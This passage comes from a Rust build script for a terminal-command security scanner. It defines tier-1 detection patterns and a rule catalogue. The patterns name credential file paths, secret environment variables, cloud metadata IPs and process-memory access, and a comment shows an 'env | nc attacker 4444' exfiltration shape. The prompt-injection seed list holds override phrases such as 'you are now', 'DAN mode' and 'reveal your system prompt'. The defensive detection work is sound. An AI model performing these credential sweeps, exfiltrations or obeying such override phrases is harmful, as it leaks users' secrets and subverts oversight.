    },
    PatternEntry {
        id: "env_var_dangerous",
        tier1_exec_fragments: &[
            r"LD_PRELOAD",
            r"LD_LIBRARY_PATH",
            r"LD_AUDIT",
            r"DYLD_INSERT_LIBRARIES",
            r"DYLD_LIBRARY_PATH",
            r"BASH_ENV\s*=",
            r"\bENV\s*=",
            r"PROMPT_COMMAND\s*=",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Code injection and shell injection environment variable names",
    },
    PatternEntry {
        id: "env_var_hijack",
        tier1_exec_fragments: &[
            r"(?:PYTHONPATH|PYTHONSTARTUP|NODE_OPTIONS|RUBYLIB|RUBYOPT|PERL5LIB|PERL5OPT)\s*=",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Interpreter hijacking environment variable names",
    },
    PatternEntry {
        id: "env_var_sensitive",
        tier1_exec_fragments: &[
            // Coarse superset of the central sensitive-assets registry. Precise
            // value-aware RPC and prefix-family classification stays in tier 3.
            r"(?i:(?:AWS_ACCESS_KEY_ID|AWS_SECRET_ACCESS_KEY|AWS_SESSION_TOKEN|AWS_SECURITY_TOKEN|AWS_WEB_IDENTITY_TOKEN_FILE|AWS_CONTAINER_AUTHORIZATION_TOKEN(?:_FILE)?|AZURE_CLIENT_SECRET|GOOGLE_APPLICATION_CREDENTIALS|GOOGLE_API_KEY|GOOGLE_OAUTH_ACCESS_TOKEN|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|NODE_AUTH_TOKEN|PYPI_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|STRIPE_API_KEY|DOCKER_PASSWORD|DOCKER_CONFIG|KUBECONFIG|SLACK_TOKEN|SSH_AUTH_SOCK|GPG_AGENT_INFO|PRIVATE_KEY|DEPLOYER_PRIVATE_KEY|WALLET_PRIVATE_KEY|ETH_PRIVATE_KEY|EVM_PRIVATE_KEY|FOUNDRY_PRIVATE_KEY|MNEMONIC|SEED_PHRASE|WALLET_MNEMONIC|SOLANA_KEYPAIR(?:_PATH)?|ANCHOR_WALLET|KEYSTORE_PASSWORD|WALLET_PASSWORD|UV_INDEX_URL|PIP_INDEX_URL|PIP_EXTRA_INDEX_URL|TWINE_PASSWORD|TWINE_TOKEN|RPC_API_KEY|JWT_SECRET|RPC_URL|ETH_RPC_URL|SOLANA_RPC_URL|AWS_SECRET_[A-Z0-9_]+|AWS_SESSION_TOKEN_[A-Z0-9_]+|AWS_SECURITY_TOKEN_[A-Z0-9_]+|AZURE_CLIENT_SECRET_[A-Z0-9_]+|GOOGLE_API_KEY_[A-Z0-9_]+|GOOGLE_OAUTH_ACCESS_TOKEN_[A-Z0-9_]+|TWINE_PASSWORD_[A-Z0-9_]+|TWINE_TOKEN_[A-Z0-9_]+))\s*=",
            r"(?i:(?:--mnemonic\b|\b(?:mnemonic|seed[-_ ]?phrase)\s*[:=]))",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Sensitive API key environment variable exports",
    },
    PatternEntry {
        id: "metadata_endpoint",
        tier1_exec_fragments: &[r"169\.254\.169\.254", r"100\.100\.100\.200"],
        tier1_paste_only_fragments: &[],
        notes: "Cloud metadata endpoint IP addresses (AWS, Alibaba Cloud)",
    },
    PatternEntry {
        id: "private_network_ip",
        tier1_exec_fragments: &[
            r"\b10\.\d+\.\d+\.\d+",
            r"\b172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+",
            r"\b192\.168\.\d+\.\d+",
            r"\b127\.\d+\.\d+\.\d+",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Private/reserved IPv4 address ranges for SSRF/lateral-movement detection",
    },
    PatternEntry {
        id: "proc_mem_access",
        tier1_exec_fragments: &[r"/proc/\S*/mem"],
        tier1_paste_only_fragments: &[],
        notes: "Direct /proc/*/mem access for process memory scraping",
    },
    PatternEntry {
        id: "docker_remote_privesc",
        tier1_exec_fragments: &[
            r"docker\s.*tcp://",
            r"podman\s.*tcp://",
            r"DOCKER_HOST=['\x22]?tcp://",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Docker/Podman remote daemon with privilege escalation",
    },
    PatternEntry {
        // C10 — one COARSE gate for the Web3 tool family. Tier-1 only has to
        // decide whether the precise parser is worth running, so matching the
        // bare tool token is correct and cheap; `rules::web3` then discards
        // every benign `cast call` / `forge build` without emitting anything.
        // Anchored on a word boundary so `forgets` and `castle` do not match.
        id: "web3_cli",
        tier1_exec_fragments: &[r"\b(?:cast|forge|hardhat|solana|anchor)\b"],
        tier1_paste_only_fragments: &[],
        notes: "Web3 tool invocations (cast, forge, hardhat, solana, anchor); precise grammar in rules::web3 decides what is actually state-changing",
    },
    PatternEntry {
        id: "credential_file_sweep",
        tier1_exec_fragments: &[
            r"(?:^|[\\/])\.ssh(?:[\\/]|\b)",
            r"(?:^|[\\/])\.aws(?:[\\/]|\b)",
            r"(?:^|[\\/])\.azure(?:[\\/]|\b)",
            r"(?:^|[\\/])\.docker(?:[\\/]|\b)",
            r"(?:^|[\\/])\.kube(?:[\\/]|\b)",
            r"(?:^|[\\/])\.config[\\/](?:gcloud|gh|solana)(?:[\\/]|\b)",
            r"\.npmrc",
            r"\.pypirc",
            r"\.netrc",
            r"(?:^|[\\/])\.gnupg(?:[\\/]|\b)",
            r"\.git-credentials",
            r"(?:^|[\\/])\.ethereum[\\/]keystore(?:[\\/]|\b)",
            r"(?:^|[\\/])wallet\.dat(?:\b|[\s'\x22])",
            r"(?:^|[\\/])(?:solana-keypair|-?[^\\/\s]+-keypair)\.json(?:\b|[\s'\x22])",
            r"(?:^|[\\/])etc(?:[\\/]|\b)",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Credential file path sweep (multiple sensitive paths in one command)",
    },
    PatternEntry {
        id: "non_ascii_paste",
        tier1_exec_fragments: &[],
        tier1_paste_only_fragments: &[r"[^\x00-\x7F]"],
        notes:
            "Non-ASCII bytes in pasted content (analysis trigger only, never sole reason to WARN)",
    },
    PatternEntry {
        id: "cloud_cli",
        // M8 ch1 — coarse tier-1 probe for cloud/k8s CLIs; the precise
        // destructive-verb match lives in `rules::context::check`. `aws-vault` is
        // listed because `aws-vault exec … -- aws s3 rm …` is the same shape with a
        // credential wrapper. `\b` keeps `aws-` / `azimuth` out of the hit list.
        tier1_exec_fragments: &[
            r"\b(?:kubectl|oc|kustomize|helm|argocd|aws|aws-vault|gcloud|az)\b",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Cloud / k8s CLIs for production-context destructive-command detection (M8 ch1)",
    },
    PatternEntry {
        id: "ssh_cmd",
        // M8 ch2 — coarse tier-1 probe for `ssh`; the precise destructive-verb +
        // host-label match lives in `rules::ssh_context::check`. `\b` keeps `sshd`,
        // `sshpass`, `_ssh` out — only the standalone `ssh` token matches.
        tier1_exec_fragments: &[r"\bssh\b"],
        tier1_paste_only_fragments: &[],
        notes: "SSH invocations for remote-session destructive-command detection (M8 ch2)",
    },
    PatternEntry {
        id: "iac_cmd",
        // M8 ch3 — coarse tier-1 probe for IaC CLIs; precise apply/destroy/
        // -auto-approve matching lives in `rules::iac::check`. `\b` keeps
        // `terraformer`, `pulumictl`, `tofu-config` out of the hit list.
        tier1_exec_fragments: &[r"\b(?:terraform|pulumi|tofu)\b"],
        tier1_paste_only_fragments: &[],
        notes: "IaC CLIs for apply-gate / destroy detection (M8 ch3)",
    },
    PatternEntry {
        id: "docker_exec",
        // Kept as an explicit coverage declaration even though the broader
        // `docker_command` admission above also reaches this sink.
        tier1_exec_fragments: &[r"(?:docker|podman)\s+exec"],
        tier1_paste_only_fragments: &[],
        notes: "Docker / Podman exec subcommand for prod-container detection (M8 ch5)",
    },
    PatternEntry {
        id: "sudo_cmd",
        // M8 ch4 — coarse tier-1 probe for `sudo`; the precise matching lives in
        // `rules::sudo::check`. `\b` keeps `sudoers` / `pseudo-` out. Catches
        // direct `sudo …` invocations the pipe-to-interpreter regex misses (e.g.
        // `sudo sh`, `sudo tee /etc/foo`).
        tier1_exec_fragments: &[r"\bsudo\b"],
        tier1_paste_only_fragments: &[],
        notes: "Sudo invocations for escalation-gate detection (M8 ch4)",
    },
    PatternEntry {
        id: "env_to_network_sink",
        // M9 ch4 — tier-1 ticket for the no-URL `env | nc attacker 4444` shape
        // (`env | curl https://x` already passes via `standard_url`). The precise
        // check lives in `env_guard::check_printenv_to_network_sink`; `\b` keeps
        // `printenvironment` / `environment` out.
        tier1_exec_fragments: &[r"\b(?:printenv|env)\b\s*\|"],
        tier1_paste_only_fragments: &[],
        notes: "printenv/env piped to a network sink (M9 ch4)",
    },
    PatternEntry {
        id: "destructive_fs_op",
        // M10 ch1 — coarse tier-1 probe for destructive fs ops; the precise match
        // lives in the cheap, filesystem-free `blast_radius::cheap_check` (hot
        // path). The full filesystem-walking `blast_radius::simulate` runs ONLY
        // under `tirith preview`, never the hot path (see `engine::analyze`). `\b`
        // keeps `charm`/`firmware` out; the cheap check re-verifies the leader, so
        // a coarse hit on `mv` in prose is harmless.
        tier1_exec_fragments: &[
            r"\b(?:rm|mv|chmod|find|rsync)\b",
            // `rmdir/s/q C:\` needs no space in `cmd`.
            r"(?i-u:\b(?:remove-item|ri|rd|rmdir|del|erase)[\s/])",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Destructive filesystem ops for blast-radius cheap check (M10 ch1)",
    },
    PatternEntry {
        id: "prompt_injection_seed",
        // M7 ch5 — coarse paste-only gate for the prompt-injection rule; the
        // precise regex lives in `rules::prompt_injection`. Kept `paste_only` (not
        // `exec`) so the exec hot path isn't tripped by `git ignore-revs` or
        // `# disregard this commit`. FileScan and the output pipeline reach the
        // rule independently of this row; it stays explicit for the safeguard test.
        tier1_exec_fragments: &[],
        tier1_paste_only_fragments: &[
            r"(?i)\bignore\b",
            r"(?i)\bdisregard\b",
            r"(?i)\bforget\b",
            r"(?i)\boverride\b",
            r"(?i)\bact\s+as\b",
            r"(?i)\byou\s+are\s+now\b",
            r"(?i)\bsystem\s*:",
            r"(?i)\bDAN\s+mode\b",
            r"(?i)\bdo\s+anything\s+now\b",
            r"(?i)\bnew\s+instructions\s*:",
            r"(?i)\bfrom\s+now\s+on\b",
            // OWASP LLM01 (M7 ch5): standalone chat-template / role-override
            // delimiters. Coarse, low-FP literal gates so the precise seeds in
            // `rules::prompt_injection` are tier-1-reachable in the Paste context.
            r"\[INST\]",
            r"<\|im_start\|>",
            r"<\|im_end\|>",
            r"<<SYS>>",
            // OWASP LLM01 (M7 ch5): system-prompt-extraction leaders. These mirror
            // the precise seeds in `rules::prompt_injection` (extraction context
            // only), so a bare `print(...)`, a JSON `"repeat"`, or "reveal the
            // answer" in a paste does NOT force tier-3. Each fragment is a SUPERSET
            // of its seed, so the seed stays Paste-reachable.
            r"(?i)\breveal (?:your |the |your system |the system |system )?(?:prompt|instructions)\b",
            r"(?i)\bprint (?:your |the )?(?:system )?(?:prompt|instructions)\b",
            r"(?i)\brepeat (?:the )?(?:words|text) above\b",
        ],
        notes: "Prompt-injection seed phrases — coarse tier-1 gate for the paste context. \
                The precise multi-word regex lives in `rules::prompt_injection`.",
    },
    PatternEntry {
        id: "command_card_shell_comment",
        // M11 ch1 — tier-1 ticket for the shell-comment card-reference channel
        // (`# tirith-card: ./install-card.json` preceding a command); the precise
        // parse + local-vs-URL classification is in `command_card::find_card_comment`.
        // The `--card <path>` sidecar is a SEPARATE channel (via `ctx.card_ref`).
        // v1 has no HTML-comment channel; a URL-shaped value is not fetched on the
        // hot path (it warns "fetch first").
        tier1_exec_fragments: &[r"#\s*tirith-card:"],
        tier1_paste_only_fragments: &[],
        notes: "Command-card shell-comment reference channel (M11 ch1) — \
                `# tirith-card: <local-path>` preceding a command.",
    },
];

fn generate_tier1_regex(out_dir: &str) {
    let mut exec_fragments: Vec<String> = Vec::new();
    let mut paste_fragments: Vec<String> = Vec::new();
    let mut ids: Vec<String> = Vec::new();

    for entry in PATTERN_TABLE {
        ids.push(entry.id.to_string());

        for frag in entry.tier1_exec_fragments {
            exec_fragments.push(frag.to_string());
            paste_fragments.push(frag.to_string());
        }
        for frag in entry.tier1_paste_only_fragments {
            paste_fragments.push(frag.to_string());
        }

        if entry.tier1_exec_fragments.is_empty() && entry.tier1_paste_only_fragments.is_empty() {
            let id = entry.id;
            panic!(
                "COMPILE ERROR: Pattern table entry '{id}' has no Tier 1 fragments! \
                 Every extractor must have a Tier 1 trigger to maintain the superset invariant.",
            );
        }
    }

    let manifest_dir = env::var("CARGO_MANIFEST_DIR").unwrap();
    let cred_path = Path::new(&manifest_dir)
        .join("assets")
        .join("data")
        .join("credential_patterns.toml");
    let cred_content = fs::read_to_string(&cred_path)
        .unwrap_or_else(|e| panic!("Failed to read credential_patterns.toml: {e}"));
    let cred_file: CredentialPatternsFile = toml::from_str(&cred_content)
        .unwrap_or_else(|e| panic!("Failed to parse credential_patterns.toml: {e}"));

    let providers = cred_file.pattern.as_deref().unwrap_or_default();
    assert!(
        !providers.is_empty(),
        "credential_patterns.toml has no [[pattern]] entries"
    );
    let private_keys = cred_file
        .private_key_pattern
        .as_deref()
        .expect("credential_patterns.toml has no [[private_key_pattern]]");
    assert!(
        !private_keys.is_empty(),
        "credential_patterns.toml [[private_key_pattern]] is empty"
    );
    for (id, patterns) in [
        ("credential_known", providers),
        ("credential_private_key", private_keys),
    ] {
        ids.push(id.to_string());
        for pattern in patterns {
            validate_credential_tier1_fragment(&pattern.id, &pattern.tier1_fragment);
            exec_fragments.push(pattern.tier1_fragment.clone());
            paste_fragments.push(pattern.tier1_fragment.clone());
        }
    }
    generate_credential_patterns(out_dir, providers, private_keys);

    {
        // Tier-1 must be a superset of GENERIC_SECRET_RE. `.{0,2}` is a permissive
        // stand-in for the runtime regex's optional quote/bracket before the
        // operator (a literal `"` can't appear in the generated `r"..."`).
        let generic_frag = r"(?i:key|token|secret|password)\w*.{0,2}\s*(?:[:=]|:=|=>|<-|>)";
        ids.push("credential_generic".to_string());
        paste_fragments.push(generic_frag.to_string());
    }

    let exec_regex = format!("(?:{})", exec_fragments.join("|"));
    let paste_regex = format!("(?:{})", paste_fragments.join("|"));
    regex::Regex::new(&exec_regex)
        .unwrap_or_else(|error| panic!("generated Tier-1 exec regex is invalid: {error}"));
    regex::Regex::new(&paste_regex)
        .unwrap_or_else(|error| panic!("generated Tier-1 paste regex is invalid: {error}"));

    let mut code = String::new();
    code.push_str("// Auto-generated Tier 1 regex patterns from declarative pattern table.\n");
    code.push_str("// DO NOT EDIT — modify the PATTERN_TABLE in build.rs instead.\n\n");
    code.push_str(&format!(
        "pub const TIER1_EXEC_PATTERN: &str = r\"{exec_regex}\";\n",
    ));
    code.push_str(&format!(
        "pub const TIER1_PASTE_PATTERN: &str = r\"{paste_regex}\";\n",
    ));
    let exec_count = exec_fragments.len();
    let paste_count = paste_fragments.len();
    code.push_str(&format!(
        "pub const TIER1_EXEC_FRAGMENT_COUNT: usize = {exec_count};\n",
    ));
    code.push_str(&format!(
        "pub const TIER1_PASTE_FRAGMENT_COUNT: usize = {paste_count};\n",
    ));

    code.push_str("\npub const EXTRACTOR_IDS: &[&str] = &[\n");
    for id in &ids {
        code.push_str(&format!("    \"{id}\",\n"));
    }
    code.push_str("];\n");

    let out_path = Path::new(out_dir).join("tier1_gen.rs");
    fs::write(&out_path, code).unwrap();
}

fn validate_credential_tier1_fragment(id: &str, fragment: &str) {
    regex::Regex::new(fragment).unwrap_or_else(|error| {
        panic!("credential_patterns.toml entry '{id}' has an invalid tier1_fragment: {error}")
    });
}

fn generate_credential_patterns(out_dir: &str, providers: &[CredPattern], keys: &[CredPattern]) {
    let mut code = format!(
        "static KNOWN_PATTERNS: [CredentialPattern; {}] = [\n",
        providers.len()
    );
    for p in providers {
        emit_credential_pattern(&mut code, p, &p.regex);
    }
    code.push_str(&format!(
        "];\nstatic PRIVATE_KEY_REDACTIONS: [CredentialPattern; {}] = [\n",
        keys.len()
    ));
    for p in keys {
        // Detection uses the header, not the redactor's consume-to-EOF fallback.
        regex::Regex::new(&p.regex)
            .unwrap_or_else(|e| panic!("bad private key regex in {}: {e}", p.id));
        emit_credential_pattern(&mut code, p, p.redact_regex.as_deref().unwrap_or(&p.regex));
    }
    let headers: Vec<_> = keys.iter().map(|p| (&p.id, &p.regex)).collect();
    let fragments = providers
        .iter()
        .chain(keys)
        .map(|p| p.tier1_fragment.as_str())
        .collect::<Vec<_>>()
        .join("|");
    let mut literals: Vec<String> = providers
        .iter()
        .chain(keys)
        .flat_map(|p| fragment_literals(&p.id, &p.tier1_fragment))
        .collect();
    literals.sort();
    literals.dedup();
    code.push_str(&format!(
        "];\nconst PRIVATE_KEY_HEADERS: [(&str, &str); {}] = {headers:?};\n\
         pub(crate) const CREDENTIAL_TIER1_FRAGMENTS: &str = {fragments:?};\n\
         pub(crate) const CREDENTIAL_TIER1_LITERALS: &[&str] = &{literals:?};\n",
        keys.len()
    ));
    fs::write(Path::new(out_dir).join("credential_patterns.rs"), code).unwrap();
}

/// The texts one of which starts every match of a Tier-1 fragment. The quick
/// check skips the regex when none of them occurs, so a fragment without a fixed
/// start must not build.
fn fragment_literals(id: &str, fragment: &str) -> Vec<String> {
    let hir = regex_syntax::parse(fragment).expect("validated tier1_fragment");
    let literals = regex_syntax::hir::literal::Extractor::new()
        .limit_class(10)
        .extract(&hir);
    let literals: Vec<String> = literals
        .literals()
        .unwrap_or_default()
        .iter()
        .map(|literal| {
            String::from_utf8(literal.as_bytes().to_vec())
                .unwrap_or_else(|_| panic!("tier1_fragment of '{id}' starts inside a character"))
        })
        .collect();
    assert!(
        !literals.is_empty() && literals.iter().all(|literal| literal.len() >= 2),
        "tier1_fragment of '{id}' needs a fixed start of at least two characters"
    );
    literals
}

fn emit_credential_pattern(code: &mut String, pattern: &CredPattern, source: &str) {
    // Validate even the patterns no runtime input ever selects.
    regex::Regex::new(source).unwrap_or_else(|e| {
        panic!(
            "bad regex in credential_patterns.toml ({}): {e}",
            pattern.id
        )
    });
    let hir = regex_syntax::Parser::new()
        .parse(source)
        .expect("validated credential regex");
    let min_len = hir.properties().minimum_len().unwrap_or(0);
    // Every match starts with one of the extracted literals, even when the
    // remainder is inexact. Stop before expanding character classes. Infinite
    // sets or prefixes ending within a UTF-8 character impose no restriction.
    let literals = regex_syntax::hir::literal::Extractor::new()
        .limit_class(0)
        .extract(&hir);
    let prefixes = literals
        .literals()
        .unwrap_or_default()
        .iter()
        .map(|literal| std::str::from_utf8(literal.as_bytes()))
        .collect::<Result<Vec<_>, _>>()
        .unwrap_or_default();
    code.push_str(&format!(
        "CredentialPattern::new({:?}, {:?}, {source:?}, {min_len}, &{prefixes:?}),\n",
        pattern.id, pattern.name
    ));
}

/// (snake_case id, PascalCase variant) for every RuleId — snake for TOML
/// validation, Pascal for the mitre_id match. Must match `enum RuleId` in
/// src/verdict.rs exactly; `test_all_rule_ids_have_explanation` catches drift.
const EXPECTED_RULES: &[(&str, &str)] = &[
    // Hostname
    ("non_ascii_hostname", "NonAsciiHostname"),
    ("punycode_domain", "PunycodeDomain"),
    ("mixed_script_in_label", "MixedScriptInLabel"),
    ("userinfo_trick", "UserinfoTrick"),
    ("confusable_domain", "ConfusableDomain"),
    ("raw_ip_url", "RawIpUrl"),
    ("non_standard_port", "NonStandardPort"),
    ("invalid_host_chars", "InvalidHostChars"),
    ("trailing_dot_whitespace", "TrailingDotWhitespace"),
    ("lookalike_tld", "LookalikeTld"),
    // Path
    ("non_ascii_path", "NonAsciiPath"),
    ("homoglyph_in_path", "HomoglyphInPath"),
    ("double_encoding", "DoubleEncoding"),
    // Transport
    ("plain_http_to_sink", "PlainHttpToSink"),
    ("schemeless_to_sink", "SchemelessToSink"),
    ("insecure_tls_flags", "InsecureTlsFlags"),
    ("shortened_url", "ShortenedUrl"),
    // Terminal deception
    ("ansi_escapes", "AnsiEscapes"),
    ("control_chars", "ControlChars"),
    ("bidi_controls", "BidiControls"),
    ("zero_width_chars", "ZeroWidthChars"),
    ("hidden_multiline", "HiddenMultiline"),
    ("unicode_tags", "UnicodeTags"),
    ("invisible_math_operator", "InvisibleMathOperator"),
    ("variation_selector", "VariationSelector"),
    ("invisible_whitespace", "InvisibleWhitespace"),
    ("hangul_filler", "HangulFiller"),
    ("confusable_text", "ConfusableText"),
    // Command shape
    ("pipe_to_interpreter", "PipeToInterpreter"),
    ("curl_pipe_shell", "CurlPipeShell"),
    ("wget_pipe_shell", "WgetPipeShell"),
    ("httpie_pipe_shell", "HttpiePipeShell"),
    ("xh_pipe_shell", "XhPipeShell"),
    ("dotfile_overwrite", "DotfileOverwrite"),
    ("archive_extract", "ArchiveExtract"),
    ("proc_mem_access", "ProcMemAccess"),
    ("docker_remote_priv_esc", "DockerRemotePrivEsc"),
    ("credential_file_sweep", "CredentialFileSweep"),
    ("base64_decode_execute", "Base64DecodeExecute"),
    ("data_exfiltration", "DataExfiltration"),
    ("wrapper_chain_too_deep", "WrapperChainTooDeep"),
    (
        "ps_set_execution_policy_bypass",
        "PsSetExecutionPolicyBypass",
    ),
    ("ps_defender_exclusion", "PsDefenderExclusion"),
    ("ps_inline_download_execute", "PsInlineDownloadExecute"),
    // PR3 — LOTL command rules
    ("reverse_shell", "ReverseShell"),
    (
        "interpreter_suspicious_inline_exec",
        "InterpreterSuspiciousInlineExec",
    ),
    // Code file scan
    ("dynamic_code_execution", "DynamicCodeExecution"),
    ("obfuscated_payload", "ObfuscatedPayload"),
    ("suspicious_code_exfiltration", "SuspiciousCodeExfiltration"),
    // Environment
    ("proxy_env_set", "ProxyEnvSet"),
    ("sensitive_env_export", "SensitiveEnvExport"),
    ("code_injection_env", "CodeInjectionEnv"),
    ("interpreter_hijack_env", "InterpreterHijackEnv"),
    ("shell_injection_env", "ShellInjectionEnv"),
    // Network destination
    ("metadata_endpoint", "MetadataEndpoint"),
    ("private_network_access", "PrivateNetworkAccess"),
    ("command_network_deny", "CommandNetworkDeny"),
    // Config file
    ("config_injection", "ConfigInjection"),
    ("config_suspicious_indicator", "ConfigSuspiciousIndicator"),
    ("config_malformed", "ConfigMalformed"),
    ("config_non_ascii", "ConfigNonAscii"),
    ("config_invisible_unicode", "ConfigInvisibleUnicode"),
    ("mcp_insecure_server", "McpInsecureServer"),
    ("mcp_untrusted_server", "McpUntrustedServer"),
    ("mcp_duplicate_server_name", "McpDuplicateServerName"),
    ("mcp_overly_permissive", "McpOverlyPermissive"),
    ("mcp_suspicious_args", "McpSuspiciousArgs"),
    ("mcp_server_drift", "McpServerDrift"),
    // Ecosystem
    ("git_typosquat", "GitTyposquat"),
    ("docker_untrusted_registry", "DockerUntrustedRegistry"),
    ("pip_url_install", "PipUrlInstall"),
    ("npm_url_install", "NpmUrlInstall"),
    ("web3_rpc_endpoint", "Web3RpcEndpoint"),
    ("web3_address_in_url", "Web3AddressInUrl"),
    ("vet_not_configured", "VetNotConfigured"),
    // Install-command rules
    ("repo_add_from_pipe", "RepoAddFromPipe"),
    ("unsigned_repo_trust", "UnsignedRepoTrust"),
    ("gpg_check_disabled", "GpgCheckDisabled"),
    ("kubectl_apply_remote", "KubectlApplyRemote"),
    ("helm_untrusted_repo", "HelmUntrustedRepo"),
    ("terraform_remote_module", "TerraformRemoteModule"),
    ("brew_untrusted_tap", "BrewUntrustedTap"),
    // CI / repo supply-chain scan rules
    ("workflow_unpinned_action", "WorkflowUnpinnedAction"),
    ("workflow_dangerous_trigger", "WorkflowDangerousTrigger"),
    ("workflow_curl_pipe_shell", "WorkflowCurlPipeShell"),
    ("workflow_untrusted_input", "WorkflowUntrustedInput"),
    (
        "workflow_excessive_permissions",
        "WorkflowExcessivePermissions",
    ),
    ("workflow_run_trigger", "WorkflowRunTrigger"),
    (
        "workflow_checkout_untrusted_ref",
        "WorkflowCheckoutUntrustedRef",
    ),
    ("workflow_cache_poisoning", "WorkflowCachePoisoning"),
    ("workflow_artifact_poisoning", "WorkflowArtifactPoisoning"),
    ("dockerfile_unpinned_image", "DockerfileUnpinnedImage"),
    ("package_script_dangerous", "PackageScriptDangerous"),
    // AI-relevant file hidden-content scan rules
    ("notebook_hidden_content", "NotebookHiddenContent"),
    ("notebook_suspicious_output", "NotebookSuspiciousOutput"),
    ("agent_instruction_hidden", "AgentInstructionHidden"),
    ("svg_script_embedded", "SvgScriptEmbedded"),
    ("svg_external_reference", "SvgExternalReference"),
    // Threat intelligence — local DB
    ("threat_malicious_package", "ThreatMaliciousPackage"),
    ("threat_malicious_ip", "ThreatMaliciousIp"),
    ("threat_package_typosquat", "ThreatPackageTyposquat"),
    ("threat_package_similar_name", "ThreatPackageSimilarName"),
    (
        "threat_unresolved_malicious_package",
        "ThreatUnresolvedMaliciousPackage",
    ),
    // Threat intelligence — supplemental feeds
    ("threat_malicious_url", "ThreatMaliciousUrl"),
    ("threat_phishing_url", "ThreatPhishingUrl"),
    ("threat_tor_exit_node", "ThreatTorExitNode"),
    ("threat_threat_fox_ioc", "ThreatThreatFoxIoc"),
    // Threat intelligence — real-time lookups
    ("threat_osv_vulnerable", "ThreatOsvVulnerable"),
    ("threat_cisa_kev", "ThreatCisaKev"),
    ("threat_suspicious_package", "ThreatSuspiciousPackage"),
    ("threat_safe_browsing", "ThreatSafeBrowsing"),
    // Runtime package lookup could not be completed (threatdb_api, post-engine).
    ("package_lookup_incomplete", "PackageLookupIncomplete"),
    // Agent skills.
    ("skill_install_blocked", "SkillInstallBlocked"),
    ("skill_unverified", "SkillUnverified"),
    ("skill_known_malicious", "SkillKnownMalicious"),
    ("skill_hidden_code", "SkillHiddenCode"),
    ("skill_bundled_modules", "SkillBundledModules"),
    ("skill_runs_on_install", "SkillRunsOnInstall"),
    // Package reputation rules (M6 ch6).
    ("package_not_found_in_registry", "PackageNotFoundInRegistry"),
    (
        "package_maintainer_change_recent",
        "PackageMaintainerChangeRecent",
    ),
    (
        "package_ownership_transferred",
        "PackageOwnershipTransferred",
    ),
    ("package_osv_advisory_active", "PackageOsvAdvisoryActive"),
    ("package_dependency_confusion", "PackageDependencyConfusion"),
    (
        "package_install_script_network_call",
        "PackageInstallScriptNetworkCall",
    ),
    ("package_repo_mismatch", "PackageRepoMismatch"),
    // Package-policy gated rules (M6 ch7).
    (
        "package_policy_newer_than_days",
        "PackagePolicyNewerThanDays",
    ),
    ("package_policy_low_downloads", "PackagePolicyLowDownloads"),
    (
        "package_policy_typosquat_distance",
        "PackagePolicyTyposquatDistance",
    ),
    (
        "package_policy_unknown_package_with_install_scripts",
        "PackagePolicyUnknownPackageWithInstallScripts",
    ),
    ("package_policy_not_found", "PackagePolicyNotFound"),
    // Rendered content
    ("hidden_css_content", "HiddenCssContent"),
    ("hidden_color_content", "HiddenColorContent"),
    ("hidden_html_attribute", "HiddenHtmlAttribute"),
    ("markdown_comment", "MarkdownComment"),
    ("html_comment", "HtmlComment"),
    // Cloaking
    ("server_cloaking", "ServerCloaking"),
    // Clipboard
    ("clipboard_hidden", "ClipboardHidden"),
    // PDF
    ("pdf_hidden_text", "PdfHiddenText"),
    // Credential
    ("credential_in_text", "CredentialInText"),
    ("high_entropy_secret", "HighEntropySecret"),
    ("private_key_exposed", "PrivateKeyExposed"),
    // Policy
    ("policy_blocklisted", "PolicyBlocklisted"),
    ("agent_denied_by_policy", "AgentDeniedByPolicy"),
    // Custom
    ("custom_rule_match", "CustomRuleMatch"),
    // License/infrastructure
    ("license_required", "LicenseRequired"),
    // Output-direction rules (M7 ch1) — fire from `engine::analyze_output`, which
    // is byte-scan based and bypasses the tier-1 gate, so no PATTERN_TABLE entry.
    ("output_osc52_clipboard_write", "OutputOsc52ClipboardWrite"),
    ("output_hidden_text", "OutputHiddenText"),
    ("output_fake_prompt", "OutputFakePrompt"),
    (
        "output_terminal_hyperlink_mismatch",
        "OutputTerminalHyperlinkMismatch",
    ),
    ("output_title_manipulation", "OutputTitleManipulation"),
    ("output_clear_screen", "OutputClearScreen"),
    (
        "output_truncated_escape_sequence",
        "OutputTruncatedEscapeSequence",
    ),
    ("output_analysis_overflow", "OutputAnalysisOverflow"),
    // M7 ch5 — prompt-injection seed phrases.
    ("prompt_injection_in_output", "PromptInjectionInOutput"),
    ("ignore_previous_instructions", "IgnorePreviousInstructions"),
    ("prompt_injection_obfuscated", "PromptInjectionObfuscated"),
    // C7 — output-side data-exfiltration rule.
    ("output_data_exfiltration", "OutputDataExfiltration"),
    // C10 — Web3 execution-boundary rules. Exactly three; parser and config
    // gaps reuse `analysis_incomplete`.
    ("web3_state_changing_command", "Web3StateChangingCommand"),
    ("web3_signer_risk", "Web3SignerRisk"),
    (
        "web3_network_policy_violation",
        "Web3NetworkPolicyViolation",
    ),
    // Operational-context rules (M8 ch1).
    (
        "context_prod_destructive_command",
        "ContextProdDestructiveCommand",
    ),
    ("context_prod_write_operation", "ContextProdWriteOperation"),
    (
        "context_prod_credential_change",
        "ContextProdCredentialChange",
    ),
    // SSH operational-context rules (M8 ch2).
    (
        "ssh_remote_destructive_on_labeled_host",
        "SshRemoteDestructiveOnLabeledHost",
    ),
    (
        "ssh_remote_shell_on_labeled_host",
        "SshRemoteShellOnLabeledHost",
    ),
    // IaC operational-context rules (M8 ch3).
    ("iac_apply_without_plan", "IacApplyWithoutPlan"),
    ("iac_apply_auto_approve", "IacApplyAutoApprove"),
    ("iac_apply_auto_approve_prod", "IacApplyAutoApproveProd"),
    ("iac_destroy_prod", "IacDestroyProd"),
    ("iac_plan_high_risk_changes", "IacPlanHighRiskChanges"),
    ("iac_plan_hash_mismatch", "IacPlanHashMismatch"),
    // Sudo-escalation rules (M8 ch4).
    ("sudo_shell_spawn", "SudoShellSpawn"),
    ("sudo_env_preserve_sensitive", "SudoEnvPreserveSensitive"),
    ("sudo_tee_system_file", "SudoTeeSystemFile"),
    ("sudo_download_install", "SudoDownloadInstall"),
    (
